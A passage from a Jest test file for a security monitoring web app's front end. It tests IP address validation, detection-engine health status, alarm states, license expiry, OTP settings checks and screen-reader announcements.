  app.licenseKey.name = 'Academic Student';
  expect(app.colorLicenseStatus("active")).toBe('white');

  expect(app.colorLicenseStatus("exceeded")).toBe('error');
  expect(app.colorLicenseStatus("expired")).toBe('warning');
  expect(app.colorLicenseStatus("invalid")).toBe('error');
  expect(app.colorLicenseStatus("pending")).toBe('warning');
});

test('colorizeChip strips suffix after +', () => {
  app.$vuetify.theme.current.dark = true;
  expect(app.colorizeChip('red+lighten-2')).toBe('red');
  app.$vuetify.theme.current.dark = false;
  expect(app.colorizeChip('red+lighten-2')).toBe('error');
});

test('colorizeChip remaps white, red, and green when theme is light', () => {
  app.$vuetify.theme.current.dark = false;
  expect(app.colorizeChip('white')).toBe('secondary');
  expect(app.colorizeChip('red')).toBe('error');
  expect(app.colorizeChip('green')).toBe('success');
  expect(app.colorizeChip('amber')).toBe('amber');
});

test('colorizeChip leaves colors alone when theme is dark', () => {
  app.$vuetify.theme.current.dark = true;
  expect(app.colorizeChip('white')).toBe('white');
  expect(app.colorizeChip('red')).toBe('red');
  expect(app.colorizeChip('green')).toBe('green');
  expect(app.colorizeChip('amber')).toBe('amber');
  app.$vuetify.theme.current.dark = false;
});

test('colorizeChip returns non-string colors unchanged', () => {
  expect(app.colorizeChip(undefined)).toBe(undefined);
  expect(app.colorizeChip(null)).toBe(null);
});

test('isIPv4', () => {
  expect(app.isIPv4('')).toBe(false);
  expect(app.isIPv4(null)).toBe(false);
  expect(app.isIPv4('foo')).toBe(false);
  expect(app.isIPv4(10)).toBe(false);
  expect(app.isIPv4('1.2.3')).toBe(false);
  expect(app.isIPv4('1.2.3.4.5')).toBe(false);
  expect(app.isIPv4('256.256.256.256')).toBe(false);
  expect(app.isIPv4('¹.¹.¹.¹')).toBe(false);
  expect(app.isIPv4('١.١.١.١')).toBe(false);
  expect(app.isIPv4('𝟣.𝟣.𝟣.𝟣')).toBe(false); // punycode
  expect(app.isIPv4('①.①.①.①')).toBe(false);
  expect(app.isIPv4('1:2:3:4:5:6:7:8')).toBe(false);
  expect(app.isIPv4('1::')).toBe(false);

  expect(app.isIPv4('0.0.0.0')).toBe(true);
  expect(app.isIPv4('127.0.0.1')).toBe(true);
  expect(app.isIPv4('255.255.255.255')).toBe(true);
});

test('isIPv6', () => {
  expect(app.isIPv6('')).toBe(false);
  expect(app.isIPv6(null)).toBe(false);
  expect(app.isIPv6('foo')).toBe(false);
  expect(app.isIPv6(10)).toBe(false);
  expect(app.isIPv6('1.2.3')).toBe(false);
  expect(app.isIPv6('1.2.3.4.5')).toBe(false);
  expect(app.isIPv6('256.256.256.256')).toBe(false);
  expect(app.isIPv6('¹.¹.¹.¹')).toBe(false);
  expect(app.isIPv6('١.١.١.١')).toBe(false);
  expect(app.isIPv6('𝟣.𝟣.𝟣.𝟣')).toBe(false); // punycode
  expect(app.isIPv6('①.①.①.①')).toBe(false);
  expect(app.isIPv6('0.0.0.0')).toBe(false);
  expect(app.isIPv6('127.0.0.1')).toBe(false);
  expect(app.isIPv6('255.255.255.255')).toBe(false);

  expect(app.isIPv6('1:2:3:4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('1::')).toBe(true);
  expect(app.isIPv6('1:2:3:4:5:6:7::')).toBe(true);
  expect(app.isIPv6('1::8')).toBe(true);
  expect(app.isIPv6('1:2:3:4:5:6::8')).toBe(true);
  expect(app.isIPv6('1:2:3:4:5:6::8')).toBe(true);
  expect(app.isIPv6('1::7:8')).toBe(true);
  expect(app.isIPv6('1:2:3:4:5::7:8')).toBe(true);
  expect(app.isIPv6('1:2:3:4:5::8')).toBe(true);
  expect(app.isIPv6('1::6:7:8')).toBe(true);
  expect(app.isIPv6('1:2:3:4::6:7:8')).toBe(true);
  expect(app.isIPv6('1:2:3:4::8')).toBe(true);
  expect(app.isIPv6('1::5:6:7:8')).toBe(true);
  expect(app.isIPv6('1:2:3::5:6:7:8')).toBe(true);
  expect(app.isIPv6('1:2:3::8')).toBe(true);
  expect(app.isIPv6('1::4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('1:2::4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('1:2::8')).toBe(true);
  expect(app.isIPv6('1::3:4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('1::3:4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('1::8')).toBe(true);
  expect(app.isIPv6('::2:3:4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('::2:3:4:5:6:7:8')).toBe(true);
  expect(app.isIPv6('::8')).toBe(true);
  expect(app.isIPv6('::')).toBe(true);
});

function testCheckForUnauthorized(url, response, authRedirectCookie, unauthorized) {
  app.showLogin = jest.fn();
  app.getCookie = jest.fn(cookie => authRedirectCookie);
  app.deleteCookie = jest.fn();

  response.request = {responseURL: url};
  var result = app.checkForUnauthorized(response);
  if (unauthorized) {
    expect(result).toBe(null);
    expect(app.showLogin).toHaveBeenCalled();
    expect(app.deleteCookie).toHaveBeenCalledWith('AUTH_REDIRECT');
  } else {
    expect(result).toBe(response);
  }
}

test('checkForUnauthorized', () => {
  testCheckForUnauthorized('/foo/', {headers: {'content-type': 'text/html'}}, null, true);
  testCheckForUnauthorized('/foo/', {headers: {'content-type': 'application/json'}}, null, false);
  testCheckForUnauthorized('/foo/', {status: 401}, null, true);
  testCheckForUnauthorized('/foo/', {status: 200}, null, false);
  testCheckForUnauthorized('/api/', {status: 401}, null, false);
  testCheckForUnauthorized('/foo/', {}, '/blah', true);
  testCheckForUnauthorized('/foo/', {}, null, false);
  testCheckForUnauthorized('/login/banner.md', {}, '/blah', false);
  testCheckForUnauthorized('/auth/self-service/login/browser', {}, '/blah', true);
});

test('correctCasing', () => {
  expect(app.correctCasing('')).toBe('');
  expect(app.correctCasing('foo')).toBe('foo');
  expect(app.correctCasing('FOO')).toBe('FOO');
  expect(app.correctCasing('yara')).toBe('YARA');
  expect(app.correctCasing('Yara')).toBe('YARA');
  expect(app.correctCasing('yArA')).toBe('YARA');
});

function verifyEngineFailureStates(gridId, e1f1, e1f2, e1f3, e2f1, e2f2, e2f3, e3f1, e3f2, e3f3, expected) {
  app.statusByGridId = {};
  app.statusByGridId[gridId] = { detections: {
    elastalert: {
      integrityFailure: e1f1,
      syncFailure: e1f2,
      migrationFailure: e1f3,
    },
    strelka: {
      integrityFailure: e2f1,
      syncFailure: e2f2,
      migrationFailure: e2f3,
    },
    suricata: {
      integrityFailure: e3f1,
      syncFailure: e3f2,
      migrationFailure: e3f3,
    },
  }}
  expect(app.isDetectionsUnhealthy()).toBe(expected);
}

test('isDetectionsUnhealthy', () => {
  // Unhealthy
  verifyEngineFailureStates('', true, false, false, true, false, false, true, false, false, true);
  verifyEngineFailureStates('', false, true, false, false, true, false, false, true, false, true);
  verifyEngineFailureStates('', false, false, true, false, false, true, false, false, true, true);
  verifyEngineFailureStates('', true, true, false, true, true, false, true, true, false, true);
  verifyEngineFailureStates('', false, true, true, false, true, true, false, true, true, true);
  verifyEngineFailureStates('', true, false, true, true, false, true, true, false, true, true);
  verifyEngineFailureStates('', true, true, true, true, true, true, true, true, true, true);
  verifyEngineFailureStates('', true, true, true, true, true, true, true, true, true, true);
  verifyEngineFailureStates('', false, false, true, true, true, true, true, true, true, true);
  verifyEngineFailureStates('', false, false, false, true, true, true, true, true, true, true);
  verifyEngineFailureStates('', false, false, false, false, true, true, true, true, true, true);
  verifyEngineFailureStates('', false, false, false, false, false, true, true, true, true, true);
  verifyEngineFailureStates('', false, false, false, false, false, false, true, true, true, true);
  verifyEngineFailureStates('', false, false, false, false, false, false, false, true, true, true);
  verifyEngineFailureStates('', false, false, false, false, false, false, false, false, true, true);

  // Remote grid unhealthy
  verifyEngineFailureStates('remote', false, false, false, false, false, false, false, false, true, true);

  // Healthy
  verifyEngineFailureStates('', false, false, false, false, false, false, false, false, false, false);

  // Neither Unhealthy nor Healthy
  app.statusByGridId[''].detections.elastalert.migrating = true
  app.statusByGridId[''].detections.strelka.importing = true
  app.statusByGridId[''].detections.suricata.syncing = true
  expect(app.isDetectionsUnhealthy()).toBe(false);
});

test('isDetectionsUpdating', () => {
  app.statusByGridId = {};
  // Unhealthy
  app.statusByGridId[''] = { detections: {
    elastalert: {
      integrityFailure: true,
    },
    strelka: {
      integrityFailure: true,
    },
    suricata: {
      integrityFailure: true,
    },
  }};
  expect(app.isDetectionsUpdating()).toBe(false);

  // All healthy
  app.statusByGridId[''].detections.elastalert.integrityFailure = false;
  expect(app.isDetectionsUpdating()).toBe(false);
  app.statusByGridId[''].detections.strelka.integrityFailure = false;
  expect(app.isDetectionsUpdating()).toBe(false);
  app.statusByGridId[''].detections.suricata.integrityFailure = false;
  expect(app.isDetectionsUpdating()).toBe(false);

  // Suricata migrating
  app.statusByGridId[''].detections.suricata.migrating = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.suricata.migrating = false;

  // Strelka migrating
  app.statusByGridId[''].detections.strelka.migrating = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.strelka.migrating = false;

  // ElastAlert migrating
  app.statusByGridId[''].detections.elastalert.migrating = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.elastalert.migrating = false;

  // Suricata importing
  app.statusByGridId[''].detections.suricata.importing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.suricata.importing = false;

  // Strelka importing
  app.statusByGridId[''].detections.strelka.importing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.strelka.importing = false;

  // ElastAlert importing
  app.statusByGridId[''].detections.elastalert.importing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.elastalert.importing = false;

  // Suricata syncing
  app.statusByGridId[''].detections.suricata.syncing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.suricata.syncing = false;

  // Strelka syncing
  app.statusByGridId[''].detections.strelka.syncing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.strelka.syncing = false;

  // ElastAlert syncing
  app.statusByGridId[''].detections.elastalert.syncing = true;
  expect(app.isDetectionsUpdating()).toBe(true);
  app.statusByGridId[''].detections.elastalert.syncing = false;
});

test('getDetectionEngines', () => {
  expect(app.getDetectionEngines()).toStrictEqual(['elastalert', 'strelka', 'suricata']);
});

test('getDetectionEngineStatusClass', () => {
  expect(app.getDetectionEngineStatusClass('unknown')).toBe('text-normal');
  app.statusByGridId[''] = { detections: { strelka: { syncing: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-normal');
  app.statusByGridId[''] = { detections: { strelka: { migrationFailure: true, syncFailure: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-warning');
  app.statusByGridId[''] = { detections: { strelka: { syncFailure: true, integrityFailure: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-warning');
  app.statusByGridId[''] = { detections: { strelka: { integrityFailure: true, syncing: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-warning');
  app.statusByGridId[''] = { detections: { strelka: { migrating: true, integrityFailure: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-normal');
  app.statusByGridId[''] = { detections: { strelka: { importing: true, migrating: true }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-normal');
  app.statusByGridId[''] = { detections: { strelka: { importing: false }}};
  expect(app.getDetectionEngineStatusClass('strelka')).toBe('text-success');
});

test('getDetectionEngineStatus', () => {
  expect(app.getDetectionEngineStatus('unknown')).toBe('Unknown');
  app.statusByGridId[''] = { detections: { strelka: { syncing: true }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('Syncing');
  app.statusByGridId[''] = { detections: { strelka: { migrationFailure: true, syncFailure: true }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('MigrationFailure');
  app.statusByGridId[''] = { detections: { strelka: { syncFailure: true, integrityFailure: true }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('IntegrityFailure');
  app.statusByGridId[''] = { detections: { strelka: { syncFailure: true, integrityFailure: false }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('SyncFailure');
  app.statusByGridId[''] = { detections: { strelka: { migrating: true, importing: true, syncing: true, integrityFailure: true }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('Migrating');
  app.statusByGridId[''] = { detections: { strelka: { importing: true, migrating: false, syncing: true }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('Importing');
  app.statusByGridId[''] = { detections: { strelka: { importing: true, migrating: false, syncing: false }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('ImportPending');
  app.statusByGridId[''] = { detections: { strelka: { importing: false }}};
  expect(app.getDetectionEngineStatus('strelka')).toBe('Healthy');
});

test('isDetectionEngineStatusUnhealthy', () => {
  // Test healthy states (returns false)
  app.statusByGridId[''] = { detections: { strelka: { migrating: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  app.statusByGridId[''] = { detections: { strelka: { importing: true, syncing: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  app.statusByGridId[''] = { detections: { strelka: { importing: true, syncing: false }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  app.statusByGridId[''] = { detections: { strelka: { syncing: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  app.statusByGridId[''] = { detections: { strelka: { pending: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  app.statusByGridId[''] = { detections: { strelka: { importing: false }}}; // Healthy
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(false);

  // Test unhealthy states (returns true)
  app.statusByGridId[''] = { detections: { strelka: { migrationFailure: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(true);

  app.statusByGridId[''] = { detections: { strelka: { syncFailure: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(true);

  app.statusByGridId[''] = { detections: { strelka: { integrityFailure: true }}};
  expect(app.isDetectionEngineStatusUnhealthy('strelka')).toBe(true);

  // Test unknown engine (similar to pending state)
  expect(app.isDetectionEngineStatusUnhealthy('unknown')).toBe(false);
});

test('showAssistantFault shows the error banner only during a fault', () => {
  const showErrorMock = mockShowError();

  app.assistantStatus = 'ok';
  app.showAssistantFault();
  expect(showErrorMock).not.toHaveBeenCalled();

  app.assistantStatus = 'fault';
  app.showAssistantFault();
  expect(showErrorMock).toHaveBeenCalledWith(app.i18n.assistantStatusFault);
  app.assistantStatus = null;
});

test('isAttentionNeeded', () => {
  app.connected = true;
  app.statusByGridId = {};
  app.statusByGridId[''] = {
    detections: {
      elastalert: {
        integrityFailure: false,
        syncFailure: false,
        migrationFailure: false,
      },
      strelka: {
        integrityFailure: false,
        syncFailure: false,
        migrationFailure: false,
      },
      suricata: {
        integrityFailure: false,
        syncFailure: false,
        migrationFailure: false,
      },
    },
    alerts: {
      newCount: 0,
    },
    grid: {
      unhealthyNodeCount: 0,
    },
  };

  expect(app.isAttentionNeeded()).toBe(false);

  // Attention when unable to connect to server
  app.connected = false;
  expect(app.isAttentionNeeded()).toBe(true);
  app.connected = true;

  // Attention when unhealthy grid count > 0
  app.statusByGridId[''].grid.unhealthyNodeCount = 1
  expect(app.isAttentionNeeded()).toBe(true);
  app.statusByGridId[''].grid.unhealthyNodeCount = 0

  // Attention when new alert count > 0
  app.statusByGridId[''].alerts.newCount = 1
  expect(app.isAttentionNeeded()).toBe(true);
  app.statusByGridId[''].alerts.newCount = 0

  // Attention when detections engines unhealthy
  app.statusByGridId[''].detections.elastalert.syncFailure = true;
  expect(app.isAttentionNeeded()).toBe(true);
  app.statusByGridId[''].detections.elastalert.syncFailure = false;

  // Attention when Onion AI reports a fault
  app.assistantStatus = 'fault';
  expect(app.isAssistantUnhealthy()).toBe(true);
  expect(app.isAttentionNeeded()).toBe(true);
  app.assistantStatus = 'unknown';
  expect(app.isAssistantUnhealthy()).toBe(false);
  expect(app.isAttentionNeeded()).toBe(false);
  app.assistantStatus = null;

  // Attention when active alarm exists
  app.statusByGridId['subgrid1'] = {
    grid: { unhealthyNodeCount: 0 },
    alerts: { newCount: 0 },
    detections: {
      elastalert: {},
      suricata: {},
      strelka: {},
    },
  };
  app.alarmStates = [{ alarmId: 'alarm-1', status: 'alarm' }];
  expect(app.isAlarmActive()).toBe(true);
  expect(app.isAlarmActive('')).toBe(true);
  expect(app.isAlarmActive('subgrid1')).toBe(false);
  expect(app.isGridUnhealthy('')).toBe(true);
  expect(app.isGridUnhealthy('subgrid1')).toBe(false);
  expect(app.getSubgridIcon('')).toBe('fa-exclamation');
  expect(app.getSubgridIcon('subgrid1')).toBe('');
  expect(app.isUnhealthy()).toBe(true);
  expect(app.isAttentionNeeded()).toBe(true);
  app.alarmStates = [{ alarmId: 'alarm-1', status: 'ok' }];
  expect(app.isAlarmActive()).toBe(false);
  expect(app.isAlarmActive('')).toBe(false);
  expect(app.isAlarmActive('subgrid1')).toBe(false);

  // Back to normal
  expect(app.isAttentionNeeded()).toBe(false);
})

test('dateAwareSort', () => {
  let items = [
    { string: 'May 28, 2024 2:00:00 PM', createTime: 'May 28, 2024 2:00:00 PM', dateOrder: 4 },
    { string: 'May 28, 2024 10:00:00 AM', createTime: 'May 28, 2024 10:00:00 AM', dateOrder: 0 },
    { string: 'May 28, 2024 11:00:00 AM', createTime: 'May 28, 2024 11:00:00 AM', dateOrder: 1 },
    { string: 'May 28, 2024 1:00:00 PM', createTime: 'May 28, 2024 1:00:00 PM', dateOrder: 3 },
    { string: 'May 28, 2024 12:00:00 PM', createTime: 'May 28, 2024 12:00:00 PM', dateOrder: 2 },
  ];

  const byCreateTime = app.dateAwareCompare('createTime');

  items.sort(byCreateTime);

  for (let i = 0; i < items.length; i++) {
    expect(items[i].dateOrder).toBe(i);
  }

  items.sort((a, b) => byCreateTime(b, a));

  for (let i = 0; i < items.length; i++) {
    expect(items[i].dateOrder).toBe(items.length - 1 - i);
  }
});

test('licenseExpiringSoon', () => {
  const date = new Date();
  app.licenseKey = { expiration: date.toISOString() };
  expect(app.isLicenseExpiringSoon()).toBe(true);

  app.licenseKey = { expiration: "2024-01-01T01:01:01Z" };
  expect(app.isLicenseExpiringSoon()).toBe(true);

  app.licenseKey = { expiration: "2054-01-01T01:01:01Z" };
  expect(app.isLicenseExpiringSoon()).toBe(false);
});

test('checkUserSecuritySettings', () => {
  app.securitySettingsAlreadyChecked = false;
  app.forceUserOtp = false;
  const data = { forceUserOtp: false };
  app.checkUserSecuritySettings(data);
  expect(app.securitySettingsAlreadyChecked).toBe(true);
  expect(app.forceUserOtp).toBe(false);
  expect(location.hash).toBe("");

  data.forceUserOtp = true;
  app.checkUserSecuritySettings(data);
  expect(app.securitySettingsAlreadyChecked).toBe(true);
  expect(app.forceUserOtp).toBe(false);
  expect(location.hash).toBe("");

  app.securitySettingsAlreadyChecked = false;
  app.checkUserSecuritySettings(data);
  expect(app.securitySettingsAlreadyChecked).toBe(false);
  expect(app.forceUserOtp).toBe(true);
  expect(location.hash).toBe("#/settings?tab=security");

  location.hash = "#/settings?alreadyhere";
  app.securitySettingsAlreadyChecked = false;
  app.checkUserSecuritySettings(data);
  expect(app.securitySettingsAlreadyChecked).toBe(false);
  expect(app.forceUserOtp).toBe(true);
  expect(location.hash).toBe("#/settings?alreadyhere");
});

test('showWarning', () => {
  var longString = 'x';
  for (var i = 0; i < 8; i++) {
    longString += longString;
  }

  app.showWarning(longString);

  expect(app.warning).toBe(true);
  expect(app.warningMessage.length).toBe(203); // truncate to 200, add "..."

  app.showWarning(longString, true);

  expect(app.warning).toBe(true);
  expect(app.warningMessage.length).toBe(longString.length);
});

test('announce', () => {
  jest.useFakeTimers();
  app.error = true;
  app.warning = true;
  app.tip = true;

  app.alertAnnouncement = 'Same & link';
  app.announce('<b>Same</b> &amp; <a href="#">link</a>', 'error');
  expect(app.alertAnnouncement).toBe(''); // cleared before the new text so repeats are re-read
  jest.runAllTimers();
  expect(app.alertAnnouncement).toBe('Same & link');

  // A newer message replaces one still pending, even from the other banner sharing the region.
  app.announce('first', 'error');
  app.announce('second', 'warning');
  jest.runAllTimers();
  expect(app.alertAnnouncement).toBe('second');

  // Regions are independent.
  app.announce('status', 'tip');
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe('status');
  expect(app.alertAnnouncement).toBe('second');

  app.announce(null, 'tip');
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe('');

  app.announce(42, 'tip');
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe('42');

  // Hidden in the same tick, so no watcher ever runs: the timer itself stays silent.
  app.announce('hidden', 'warning');
  app.warning = false;
  jest.runAllTimers();
  expect(app.alertAnnouncement).toBe('');

  app.error = false;
  app.tip = false;
  jest.useRealTimers();
});

test('muteSnackbarLiveRegion', () => {
  const wrapper = document.createElement('div');
  wrapper.innerHTML = '<div class="v-snackbar__content" role="status" aria-live="polite">msg</div><div role="status">other</div>';

  app.muteSnackbarLiveRegion({ el: wrapper });

  const content = wrapper.querySelector('.v-snackbar__content');
  expect(content.getAttribute('role')).toBe('status'); // kept: e2e tests select snackbars by it
  expect(content.getAttribute('aria-live')).toBe('off');
  expect(content.textContent).toBe('msg');
  expect(wrapper.lastChild.hasAttribute('aria-live')).toBe(false);

  expect(() => app.muteSnackbarLiveRegion({ el: null })).not.toThrow();
});

test('exposeAnnouncementsToModals', () => {
  const owns = (id) => document.getElementById(id).getAttribute('aria-owns');

  // A lower dialog that owned the regions, the loading overlay's modal on top, and one still fading out.
  document.body.innerHTML =
    '<div id="d1" class="v-overlay v-overlay--active" aria-modal="true" aria-owns="x alert-announcement status-announcement"></div>' +
    '<div class="v-overlay v-overlay--active"><div id="d2" aria-modal="true"></div></div>' +
    '<div id="d3" class="v-overlay" aria-modal="true" aria-owns="alert-announcement"></div>' +
    '<div id="d4" class="v-overlay v-overlay--active" aria-modal="false"></div>';

  app.exposeAnnouncementsToModals();
  app.exposeAnnouncementsToModals();

  expect(owns('d1')).toBe('x'); // other owned ids are kept
  expect(owns('d2')).toBe('alert-announcement status-announcement');
  expect(document.getElementById('d3').hasAttribute('aria-owns')).toBe(false);
  expect(document.getElementById('d4').hasAttribute('aria-owns')).toBe(false);

  // Once the top modal closes, ownership moves back down.
  document.getElementById('d2').parentElement.classList.remove('v-overlay--active');
  app.exposeAnnouncementsToModals();
  expect(owns('d1')).toBe('x alert-announcement status-announcement');
  expect(document.getElementById('d2').hasAttribute('aria-owns')).toBe(false);

  // No open modal: nothing owns them.
  document.body.innerHTML = '<div id="d5" class="v-overlay" aria-modal="true" aria-owns="status-announcement"></div>';
  app.exposeAnnouncementsToModals();
  expect(document.getElementById('d5').hasAttribute('aria-owns')).toBe(false);

  document.body.innerHTML = '';
});

test('clearClosedAnnouncements', () => {
  jest.useFakeTimers();
  const show = (banner, text) => {
    app[banner] = true;
    app.announce(text, banner);
    jest.runAllTimers();
  };

  // Error and warning share a region; closing the one not being read keeps the text.
  show('error', 'err');
  show('warning', 'warn');
  show('tip', 'tip');
  app.error = false;
  app.clearClosedAnnouncements();
  expect(app.alertAnnouncement).toBe('warn');
  expect(app.statusAnnouncement).toBe('tip');
  app.warning = false;
  app.clearClosedAnnouncements();
  expect(app.alertAnnouncement).toBe('');

  // Closing the one being read clears it, even though the error stays open.
  show('error', 'err');
  show('warning', 'warn');
  app.warning = false;
  app.clearClosedAnnouncements();
  expect(app.error).toBe(true);
  expect(app.alertAnnouncement).toBe('');
  expect(app.statusAnnouncement).toBe('tip');
  app.error = false;

  app.tip = false;
  app.clearClosedAnnouncements();
  expect(app.statusAnnouncement).toBe('');

  // Same on the status region: info read over an open tip, then closed.
  show('tip', 'tip');
  show('info', 'info');
  app.info = false;
  app.clearClosedAnnouncements();
  expect(app.statusAnnouncement).toBe('');

  // startLoading() hides the error before its text lands; nothing is read.
  show('error', 'old');
  app.announce('gone', 'error');
  app.startLoading();
  jest.runAllTimers();
  expect(app.error).toBe(false);
  expect(app.alertAnnouncement).toBe('');

  app.tip = false;
  app.loading = false;
  jest.useRealTimers();
});

test('banner flags are watched to clear closed announcements', () => {
  const watch = app.$options.watch;
  ['error', 'warning', 'info', 'tip'].forEach(banner => {
    expect(watch[banner]).toBe('clearClosedAnnouncements');
  });
});

test('announce exposes regions to open modals', () => {
  jest.useFakeTimers();
  document.body.innerHTML = '<div id="dlg" class="v-overlay v-overlay--active" aria-modal="true"></div>';

  app.error = true;
  app.announce('in a dialog', 'error');
  expect(document.getElementById('dlg').hasAttribute('aria-owns')).toBe(false);
  jest.runAllTimers();
  expect(document.getElementById('dlg').getAttribute('aria-owns')).toBe('alert-announcement status-announcement');
  expect(app.alertAnnouncement).toBe('in a dialog');

  app.error = false;
  document.body.innerHTML = '';
  jest.useRealTimers();
});

test('banner helpers announce to screen readers', () => {
  jest.useFakeTimers();
  app.alertAnnouncement = '';
  app.statusAnnouncement = '';
  const showError = app.showError;
  app.showError = global.origShowError || app.showError;

  app.showError('Something failed');
  jest.runAllTimers();
  expect(app.alertAnnouncement).toBe('Something failed');

  app.showWarning('<i>Careful</i>', true);
  jest.runAllTimers();
  expect(app.alertAnnouncement).toBe('Careful');

  app.showInfo('Heads up');
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe('Heads up');

  app.showTip('Saved');
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe('Saved');

  app.showError({ name: 'CanceledError' });
  jest.runAllTimers();
  expect(app.statusAnnouncement).toBe(app.i18n.requestCanceled);
  expect(app.alertAnnouncement).toBe('Careful');

  app.showError = showError;
  jest.useRealTimers();
});

test('hasSubgrids', () => {
  app.subgrids = null;
  expect(app.hasSubgrids()).toBe(false);

  app.subgrids = [];
  expect(app.hasSubgrids()).toBe(false);

  app.subgrids = [{}];
  expect(app.hasSubgrids()).toBe(false);

  app.user = { roles: ['subgrid-superuser'] };
  expect(app.hasSubgrids()).toBe(true);
});

test('adjustSubgridColVisibility', () => {
  const origFn = app.updateColumnClass;
  const origHasSubgrids = app.hasSubgrids;
  const headers = [
    { title: 'Grid ID', value: 'gridId', align: 'd-none' },
    { title: 'Other Column', value: 'other', align: 'd-none' },
  ];
  app.i18n = { gridId: 'Grid ID' };

  app.hasSubgrids = jest.fn(() => true);
  app.updateColumnClass = jest.fn();
  app.adjustSubgridColVisibility(headers);

  expect(app.updateColumnClass).toHaveBeenCalledWith(headers, 'Grid ID', true);

  app.hasSubgrids = jest.fn(() => false);
  app.updateColumnClass = jest.fn();
  app.adjustSubgridColVisibility(headers);

  expect(app.updateColumnClass).toHaveBeenCalledWith(headers, 'Grid ID', false);
  app.updateColumnClass = origFn;
  app.hasSubgrids = origHasSubgrids;
});

test('updateColumnClass', () => {
  const headers = [
    { title: 'Column 1', value: 'col1', align: 'd-none' },
    { title: 'Column 2', value: 'col2', align: 'd-none' },
  ];

  app.updateColumnClass(headers, 'Column 1', true, 'd-md-table-cell');
  expect(headers[0].align).toBe(' d-none d-md-table-cell');
  expect(headers[1].align).toBe('d-none');

  app.updateColumnClass(headers, 'Column 2', false, 'd-md-table-cell');
  expect(headers[0].align).toBe(' d-none d-md-table-cell');
  expect(headers[1].align).toBe(' d-none');

  app.updateColumnClass(headers, 'NonExistentColumn', true, 'd-md-table-cell');
  expect(headers[0].align).toBe(' d-none d-md-table-cell');
  expect(headers[1].align).toBe(' d-none');
});

test('loadGridInfo', async () => {
  resetPapi();
  var idx = 0;
  const mock = jest.fn((req, data) => {
    idx++;
    if (data['params']['gridId'] == 'g1') {
      throw Error("something");
    }
    return {data: {foo:idx}};
  });
  app.papi.get = mock;

  app.gridInfo = {};
  app.user = { roles: ['subgrid-superuser'] };
  app.subgrids = [{id: 'g1'},{id: 'g2'}];
  await expect(() => 
    app.loadSubgridInfo()
  ).rejects.toThrow(Error);

  expect(mock).toHaveBeenCalledWith('info', { params: { gridId: 'g1' }});
  expect(mock).toHaveBeenCalledWith('info', { params: { gridId: 'g2' }});
  expect(app.gridInfo['g1']).toBeUndefined();
  expect(app.gridInfo['g2']).toStrictEqual({foo:2});
});

test('loadSubgridInfo collects alarm states from subgrids', async () => {
  const mock = jest.fn((endpoint, options) => {
    const gridId = options?.params?.gridId;
    if (endpoint === 'info') {
      return Promise.resolve({ data: { name: `Info-${gridId}` } });
    }
    if (endpoint === 'alarms/states') {
      if (gridId === 'g1') {
        return Promise.resolve({ data: [{ alarmId: 'alarm-g1', status: 'alarm' }] });
      }
      if (gridId === 'g2') {
        return Promise.reject(new Error('alarms not supported'));
      }
    }
    return Promise.resolve({ data: {} });
  });
  app.papi.get = mock;

  app.gridInfo = {};
  app.alarmStates = [{ alarmId: 'alarm-local', status: 'ok', gridId: '' }];
  app.subgrids = [{ id: 'g1' }, { id: 'g2' }];

  await app.loadSubgridInfo();

  expect(app.gridInfo['g1']).toEqual({ name: 'Info-g1' });
  expect(app.gridInfo['g2']).toEqual({ name: 'Info-g2' });
  expect(mock).toHaveBeenCalledWith('alarms/states', { params: { gridId: 'g1' } });
  expect(mock).toHaveBeenCalledWith('alarms/states', { params: { gridId: 'g2' } });

  expect(app.isAlarmActive('g1')).toBe(true);
  expect(app.isAlarmActive('g2')).toBe(false);
  expect(app.isAlarmActive('')).toBe(false);
});

test('setSubgridAlarmStates replaces states for specific grid and keeps other grids intact', () => {
  app.alarmStates = [
    { alarmId: 'local-1', status: 'alarm', gridId: '' },
    { alarmId: 'sub-1', status: 'alarm', gridId: 'subgrid1' },
  ];

  app.setSubgridAlarmStates('subgrid1', [{ alarmId: 'sub-2', status: 'ok' }]);

  expect(app.alarmStates).toEqual([
